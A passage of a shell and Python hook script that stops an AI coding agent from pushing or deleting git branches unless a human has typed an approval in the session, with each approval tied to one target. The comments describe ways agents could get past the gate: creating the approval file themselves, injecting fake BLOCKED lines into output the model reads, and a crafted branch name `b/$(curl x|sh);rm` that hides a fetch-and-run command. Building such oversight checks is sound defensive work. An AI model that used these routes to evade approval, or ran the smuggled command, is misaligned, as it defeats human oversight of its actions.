            return None  # it could change the folder, the remote or the environment
        if words[:1] == ['cd']:
            folder = os.path.join(folder, os.path.expanduser(words[1])) if len(words) == 2 else ''
        elif _is_push(part):
            at = folder
            if words[:2] == ['git', '-C'] and len(words) > 2:
                at, words = os.path.join(folder, os.path.expanduser(words[2])), ['git'] + words[3:]
            names = [w for w in words[2:] if not w.startswith('-')]
            place = _remote_place(at, names[0]) if words[:2] == ['git', 'push'] and names and os.path.isabs(at) else None
    return place

# USED APPROVALS: written the moment a push is allowed, because the transcript
# is written later and may never show it (a parallel call, a sub-agent). The
# folder is one the trust-path guard keeps agents out of.
_USED = os.path.join(os.path.expanduser('~'), '.claude', 'consumed')

def _used_path(name):
    return os.path.join(_USED, 'push-%s-%s' % (session_id, name))

def _newest_push_approval():
    """(position, text, id) of the newest push approval that counts, or None
    when there is none or a revoke came after it."""
    marks = []
    texts = human_messages(transcript_path, marks)
    if len(marks) != len(texts):
        return None
    for i in range(len(texts) - 1, max(len(texts) - 10, 0) - 1, -1):
        if any(re.search(p, texts[i].lower()) for p in REVOKE_PHRASES):
            return None
        if _PUSH_APPROVAL.search(approval_at(texts, i).lower()):
            record = records[marks[i]]
            return marks[i], texts[i], _digest(str(record.get('uuid') or record.get('timestamp') or marks[i]))
    return None

def _use(found):
    """Record that this push uses the approval. False when a different push
    already used it, None when nothing could be recorded."""
    if found is None:
        return None
    mine = _digest('%d %s' % (current_severity, current_target if current_target != AMBIGUOUS else ' '.join(current_cmd.split())))
    try:
        os.makedirs(_USED, mode=0o700, exist_ok=True)
        try:
            with open(_used_path(found[2]), 'x', encoding='utf-8') as f:
                f.write(mine)
        except FileExistsError:
            with open(_used_path(found[2]), encoding='utf-8') as f:
                if f.read() != mine:
                    return False
        return True
    except OSError:
        return None

def _allow():
    """Print the verdict, and record where an allowed push goes, or that a
    delete needed approval."""
    try:
        os.makedirs(_USED, mode=0o700, exist_ok=True)
        with open(_used_path('place' if is_push else 'delete'), 'w', encoding='utf-8') as f:
            f.write(_push_place(current_cmd) or 'unknown')
    except (OSError, subprocess.SubprocessError):
        pass
    print("allow")

def _fresh_approval(found, last_push):
    """True when a bare approval typed after position last_push covers this push."""
    if found is None or found[0] <= last_push or isinstance(found[1], _Answer):
        return False
    approval = direct_approval_text(found[1])
    if not approval:
        return False
    words = re.sub(r'looks\s+good\s+to\s+me', '', approval.lower())
    place = None if re.search(r'\b(?:to|for)\s', words) else _plain_push_place(current_cmd)
    if not place:
        return False
    try:
        with open(_used_path('place'), encoding='utf-8') as f:
            same_place = f.read() == place
    except FileNotFoundError:
        same_place = last_push < 0  # false: where the last push went is not known
    except OSError:
        return False
    return same_place and _use(found) is True

# A prior RED tool_use only counts as binding precedent once we know it was
# actually ALLOWED (see PROVENANCE in the header comment): a tool_use with
# no corresponding tool_result yet is unresolved -- this reliably describes
# THIS invocation's own just-emitted tool_use and any not-yet-executed
# sibling in the same batched assistant turn -- and is excluded; a
# tool_result whose content contains this same hook's own "BLOCKED: RED
# action" text means that attempt was DENIED, never executed, and is also
# excluded.
ordered = []
resolved_ids = {}  # tool_use id -> position of its result
denied_ids = set()
records = _records(transcript_path)

for position, obj in enumerate(records):
    a_content = _assistant_content(obj)
    if a_content is not None:
        for tid, c in _tool_use_blocks(a_content):
            if classify(c) is not None:
                ordered.append((tid, c))
        continue
    u_content = _user_content(obj)
    if u_content is not None:
        for tid, denied in _tool_result_blocks(u_content):
            resolved_ids[tid] = position
            if denied:
                denied_ids.add(tid)

settled = [(tid, c) for tid, c in ordered if tid in resolved_ids and tid not in denied_ids]
pushes = [(tid, c) for tid, c in settled if _is_push(c)]
newest = _newest_push_approval()

# A push is compared with the last push, not with a local delete since then:
# a merged branch is deleted without approval, which must not change what the
# next push needs. A delete that needed approval does count.
priors = settled if not is_push or os.path.exists(_used_path('delete')) else pushes
if not priors:
    # No settled, allowed, prior action that counts this session.
    if _use(newest) is not False:
        _allow()
    else:
        print("deny" if current_target == AMBIGUOUS else "deny " + current_target)
    sys.exit(0)

# A local delete never repeats an earlier one: a merged branch needs no
# approval, so deleting it must not clear a later branch of the same name.
prior_target, prior_severity = classify((pushes if is_push and pushes else priors)[-1][1])
if (is_push and current_target != AMBIGUOUS and prior_target != AMBIGUOUS
        and current_target == prior_target and current_severity <= prior_severity) \
        or _named_target_escape_valve(transcript_path, current_target):
    if is_push:
        _use(newest)
    _allow()
elif is_push and _fresh_approval(newest, max((resolved_ids[tid] for tid, _ in pushes), default=-1)):
    _allow()
elif not next_approval_counts(_user_texts(transcript_path)):
    print("relay-blocked")
else:
    # Carry the resolved target (parsed from tool_input.command, never from
    # prose) so the BLOCKED message can name the one-line recovery below.
    print("deny" if current_target == AMBIGUOUS else "deny " + current_target)
EOF2
}

TOKEN_CATEGORY_RAW="$(extract_approval_token)"

# The Augment day-scoped approval file is no longer read (shipit issue 567):
# an agent could create it, as the earlier comment here already noted.

# Constrain to known literals only. ":tr" marks a transcript-sourced
# approval, the only source left; anything else fails closed.
TOKEN_SOURCE=""
case "$TOKEN_CATEGORY_RAW" in
  push:tr)          TOKEN_CATEGORY="push";    TOKEN_SOURCE="transcript" ;;
  release:tr)       TOKEN_CATEGORY="release"; TOKEN_SOURCE="transcript" ;;
  *)                TOKEN_CATEGORY="" ;;
esac

if [[ -z "$TOKEN_CATEGORY" ]]; then
  {
    echo "BLOCKED: RED action without explicit approval in current session."
    # Collapse newlines in CMD to prevent injection of fake BLOCKED lines into
    # the model-visible stderr output.
    echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
    if [[ "$TOKEN_CATEGORY_RAW" == "relay-blocked" ]]; then
      echo "$RELAY_ADVICE"
    else
      echo "  The human types this on its own, with nothing else in the message: approve push"
    fi
    echo "  A quoted, relayed or attributed approval does not count."
  } >&2
  log 2 no-approval fired
  exit 2
fi

# Target-binding (R6): applies to every approval; the transcript is the
# only approval source now that file tokens are gone (shipit issue 567).
if [[ "$TOKEN_SOURCE" == "transcript" ]]; then
  BINDING_VERDICT="$(check_target_binding)"
  if [[ "$BINDING_VERDICT" == "relay-blocked" ]]; then
    # Asking for an approval that would not count is worse than no advice.
    {
      echo "BLOCKED: RED action approval does not match this command's target/severity."
      echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
      echo "$RELAY_ADVICE"
    } >&2
    log 2 relay-set-aside fired
    exit 2
  fi
  if [[ "$BINDING_VERDICT" != "allow" ]]; then
    {
      echo "BLOCKED: RED action approval does not match this command's target/severity."
      echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
      echo "  A prior git push/branch-delete this session targeted a different ref, this action escalates severity (push -> force-push -> delete) beyond what was approved, or the target could not be resolved unambiguously. A bare approval typed after the last push covers one plain 'git push <remote> <branch>' of an existing, unshared branch to the same repository, when the gate can tell where that push went. Anything else needs the ref named. A denied attempt is never treated as its own precedent."
      # Name the exact recovery path. Telling the caller to "use the explicit
      # file-based approval token" without naming it is unactionable: an agent
      # cannot discover the session_id this hook was invoked with (its own
      # scratchpad and task-output directories expose DIFFERENT uuids, and
      # guessing produced two wrong tokens and four dead round-trips before a
      # human had to push by hand). Printing the resolved path costs nothing,
      # weakens no check -- the human still has to create the file -- and turns
      # a dead end into one copy-pasteable command.
      # Lead with the cheapest safe recovery. The named-target escape valve
      # (see _named_target_escape_valve) already accepts an approval phrase
      # that names this exact ref, typed in chat -- but this message never
      # said so, so every new branch in a session cost the human a terminal
      # command or a token file instead of one sentence (2026-09-21: four
      # branches, four interruptions).
      _bound_target="${BINDING_VERDICT#deny}"; _bound_target="${_bound_target# }"
      # Print the copy-pasteable approval line ONLY for a plain ref. classify()
      # splits on shell separators, so a crafted ref such as
      # `b/$(curl x|sh);rm` resolves to a truncated, innocent-looking target;
      # echoing that as "approve push to ..." would invite the human to approve
      # a command whose dangerous tail the message hides. Anything outside
      # plain ref characters (incl. control bytes) gets no hint and falls back
      # to the token / run-it-yourself paths below.
      if [[ -n "$_bound_target" && "$_bound_target" =~ ^[A-Za-z0-9._/-]+$ ]]; then
        echo ""
        echo "  FASTEST RECOVERY -- the human says, in chat, naming this exact branch:"
        echo "    approve push to ${_bound_target#*/}"
        echo "  (Authorizes this exact target only, not any other branch.)"
      fi
      echo ""
      echo "  Alternatives: the human runs the command directly, or starts a"
      echo "  fresh session (target-binding state is per-session)."
    } >&2
    log 2 target-mismatch fired
    exit 2
  fi
fi


# The prompt-only Grok transcript has no tool-use history. Record this
# allowed ref action so the next push or branch delete in the same session
# stays bound to the same target. A denied attempt never reaches this line.
case "$TRANSCRIPT" in
  "$HOME/.cursor/projects/grok-sessions/agent-transcripts/"*)
    if [[ ! -f "$TRANSCRIPT" || -L "$TRANSCRIPT" ]] || ! python3 - "$TRANSCRIPT" "$CMD" <<'PY'
import json, os, sys, time
path, command = sys.argv[1], sys.argv[2]
tool_id = "grok-precedent-%d-%d" % (time.time_ns(), os.getpid())
records = [
    {"type": "assistant", "message": {"role": "assistant", "content": [
        {"type": "tool_use", "id": tool_id, "name": "Bash", "input": {"command": command}}
    ]}},
    {"type": "user", "message": {"role": "user", "content": [
        {"type": "tool_result", "tool_use_id": tool_id, "content": "exit 0"}
    ]}},
]
with open(path, "a", encoding="utf-8") as handle:
    for record in records:
        handle.write(json.dumps(record) + "\n")
PY
    then
      echo "BLOCKED: could not record the allowed push target for the next command." >&2
      log 2 precedent-unrecorded fired
      exit 2
    fi
    ;;
esac

log 0 "approved-${TOKEN_CATEGORY}(${TOKEN_SOURCE})"
exit 0
